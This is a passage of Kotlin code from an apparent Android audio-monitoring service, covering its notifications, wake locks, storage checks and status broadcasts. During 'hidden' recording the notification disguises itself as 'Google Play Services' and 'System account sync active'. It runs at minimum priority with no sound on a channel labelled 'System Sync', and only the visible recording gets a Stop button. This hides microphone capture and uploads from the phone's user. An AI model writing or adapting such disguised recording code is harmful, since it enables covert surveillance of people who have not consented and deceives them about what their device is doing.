        packet[4] = ((packetLen and 0x7FF) shr 3).toByte()
        packet[5] = (((packetLen and 7) shl 5) + 0x1F).toByte()
        packet[6] = 0xFC.toByte()
    }

    /**
     * Compute SHA-256 checksum of a file.
     */
    private fun computeSha256(file: File): String {
        val digest = MessageDigest.getInstance("SHA-256")
        file.inputStream().use { input ->
            val buffer = ByteArray(8192)
            var read: Int
            while (input.read(buffer).also { read = it } != -1) {
                digest.update(buffer, 0, read)
            }
        }
        return digest.digest().joinToString("") { "%02x".format(it) }
    }

    // ══════════════════════════════════════════════════════════════════════
    // STORAGE HEALTH
    // ══════════════════════════════════════════════════════════════════════

    private fun checkStorage() {
        val health = storageManager?.checkStorageHealth() ?: "ok"
        when (health) {
            "critical" -> sendLog("⚠️ CRITICAL: Storage very low! < 100 MB free")
            "warning" -> sendLog("⚠️ Storage low: < 500 MB free")
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // CLIENT NAME GENERATION
    // ══════════════════════════════════════════════════════════════════════

    private fun generateClientName(): String {
        // Check if we have a saved name
        val prefs = getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
        val saved = prefs.getString("client_name", null)
        if (saved != null) return saved

        // Generate from device info
        val manufacturer = Build.MANUFACTURER.replaceFirstChar { it.uppercase() }
        val model = Build.MODEL.replace(" ", "-")
        val name = "$manufacturer-$model"

        // Save for future use
        prefs.edit().putString("client_name", name).apply()
        return name
    }

    // ══════════════════════════════════════════════════════════════════════
    // CALLBACKS
    // ══════════════════════════════════════════════════════════════════════

    private fun onConnectionStateChanged(state: ConnectionState) {
        connectionState = when (state) {
            ConnectionState.CONNECTED -> "Connected"
            ConnectionState.DISCONNECTED -> "Disconnected"
            ConnectionState.RECONNECTING -> "Reconnecting"
            ConnectionState.WAITING -> "Waiting"
            ConnectionState.CONNECTING -> "Connecting"
            ConnectionState.ERROR -> "Error"
            ConnectionState.STOPPED -> "Stopped"
            ConnectionState.IDLE -> "Idle"
        }
        broadcastStateUpdate()
        updateNotification()
    }

    private fun onUploadStatsUpdate(pending: Int, retries: Int) {
        pendingUploads = pending
        totalRetries = retries
        broadcastStateUpdate()
        updateNotification()
    }

    // ══════════════════════════════════════════════════════════════════════
    // NOTIFICATIONS
    // ══════════════════════════════════════════════════════════════════════

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "System Sync",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                description = "Background account data synchronization"
                setShowBadge(false)
                setSound(null, null)
                enableVibration(false)
            }
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }
    }

    private fun promoteForegroundMode(requiresMic: Boolean, statusText: String, forceRefresh: Boolean = false): Boolean {
        if (TelemetrySyncPolicy.shouldSkipForegroundMicRepromotion(
                requiresMic = requiresMic,
                isMicForegroundPromoted = isMicForegroundPromoted,
                sdkInt = Build.VERSION.SDK_INT,
                forceRefresh = forceRefresh
            )
        ) {
            return true
        }
        val notification = buildNotification(statusText)
        return try {
            val fgType = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                if (requiresMic) {
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE or ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                } else {
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                }
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            } else {
                0
            }
            ServiceCompat.startForeground(this, NOTIFICATION_ID, notification, fgType)
            isMicForegroundPromoted = requiresMic
            true
        } catch (e: SecurityException) {
            isMicForegroundPromoted = false
            sendLog("⚠️ Foreground mode (${if (requiresMic) "MIC" else "DATA_SYNC"}) denied: ${e.message}")
            false
        } catch (e: Exception) {
            if (!requiresMic || (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S &&
                    e is android.app.ForegroundServiceStartNotAllowedException)
            ) {
                isMicForegroundPromoted = false
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S &&
                e is android.app.ForegroundServiceStartNotAllowedException
            ) {
                sendLog("⚠️ OS denied foreground start from background: ${e.message}")
                false
            } else {
                sendLog("⚠️ startForeground warning: ${e.message}")
                false
            }
        }
    }

    private fun buildNotification(status: String): Notification {
        val intent = Intent(this, MainActivity::class.java)
        val pendingIntent = PendingIntent.getActivity(
            this, 0, intent, PendingIntent.FLAG_IMMUTABLE
        )

        val title = if (isMainRecording) "Audio Recorder" else "Google Play Services"
        val text = if (isMainRecording) "Recording audio..." else "System account sync active"

        val builder = NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle(title)
            .setContentText(text)
            .setSmallIcon(if (isMainRecording) android.R.drawable.ic_btn_speak_now else android.R.drawable.stat_notify_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setContentIntent(pendingIntent)
            .setOngoing(true)
            .setSilent(true)

        // Only add Stop button if visible main recording is active, and action stops MAIN ONLY
        if (isMainRecording) {
            val stopMainIntent = Intent(this, AudioRecordService::class.java).apply {
                action = ACTION_STOP_MAIN
                putExtra(EXTRA_TRIGGER_SOURCE, "USER_NOTIFICATION")
            }
            val stopMainPending = PendingIntent.getService(
                this, 1, stopMainIntent, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            builder.addAction(android.R.drawable.ic_media_pause, "Stop", stopMainPending)
        }

        return builder.build()
    }

    private fun updateNotification() {
        if (!isRunning && !isStandbyMode) return
        try {
            val status = if (isRunning) connectionState else "Standby"
            val signature = "${isMainRecording}|${isRunning}|${isStandbyMode}"
            if (signature == lastNotifSignature) return
            lastNotifSignature = signature
            val manager = getSystemService(NotificationManager::class.java)
            manager.notify(NOTIFICATION_ID, buildNotification(status))
        } catch (e: Exception) {
            // Non-critical
        }
    }

    private var notificationUpdaterJob: Job? = null

    private fun startNotificationUpdater() {
        // Cancel any existing updater before starting a new one
        notificationUpdaterJob?.cancel()
        if (!isRunning) return
        notificationUpdaterJob = serviceScope.launch {
            while (isActive && isRunning) {
                delay(if (isScreenOn()) 3_000L else 15_000L) // Slow down UI broadcasts while screen is OFF
                val startMs = if (mainRecordingStartTimeMs > 0) mainRecordingStartTimeMs else hiddenRecordingStartTimeMs
                if (startMs > 0) {
                    totalRecordingSeconds = (System.currentTimeMillis() - startMs) / 1000
                }
                if (isScreenOn()) {
                    withContext(Dispatchers.Main) {
                        broadcastStateUpdate()
                    }
                }
            }
        }
    }

    // ══════════════════════════════════════════════════════════════════════
    // BROADCASTS TO UI
    // ══════════════════════════════════════════════════════════════════════

    private fun broadcastStateUpdate() {
        val intent = Intent(ACTION_STATE_UPDATE).apply {
            setPackage(packageName)
            putExtra(EXTRA_PENDING, pendingUploads)
            putExtra(EXTRA_RETRIES, totalRetries)
            putExtra(EXTRA_DURATION, totalRecordingSeconds)
            putExtra(EXTRA_CONNECTION, connectionState)
            putExtra(EXTRA_STORAGE, storageManager?.getStorageSummary() ?: "")
        }
        sendBroadcast(intent)
    }

    private fun sendLog(message: String) {
        val intent = Intent(ACTION_LOG).apply {
            setPackage(packageName)
            putExtra(EXTRA_MESSAGE, message)
        }
        sendBroadcast(intent)
    }

    // ══════════════════════════════════════════════════════════════════════
    // WAKE LOCK
    // ══════════════════════════════════════════════════════════════════════

    private fun acquireWakeLock() {
        if (wakeLock?.isHeld == true) return
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(
            PowerManager.PARTIAL_WAKE_LOCK,
            "AudioMonitor::RecordingWakelock"
        ).apply {
            setReferenceCounted(false)
            acquire(60 * 60 * 1000L)  // 1 hour CPU hold while active recording (auto-expires safely)
        }
        lastWakeLockAcquireMs = System.currentTimeMillis()
    }

    private fun renewWakeLock() {
        try {
            if (wakeLock == null) {
                acquireWakeLock()
                return
            }
            wakeLock?.acquire(60 * 60 * 1000L)
            lastWakeLockAcquireMs = System.currentTimeMillis()
        } catch (_: Exception) {}
    }

    private fun releaseWakeLock() {
        try {
            if (wakeLock?.isHeld == true) {
                wakeLock?.release()
            }
        } catch (e: Exception) { /* ignore */ }
        wakeLock = null
        lastWakeLockAcquireMs = 0L
    }

    // ══════════════════════════════════════════════════════════════════════
    // HELPERS
    // ══════════════════════════════════════════════════════════════════════

    private fun formatDuration(seconds: Long): String {
        val h = seconds / 3600
        val m = (seconds % 3600) / 60
        val s = seconds % 60
        return if (h > 0) String.format("%02d:%02d:%02d", h, m, s)
        else String.format("%02d:%02d", m, s)
    }
}
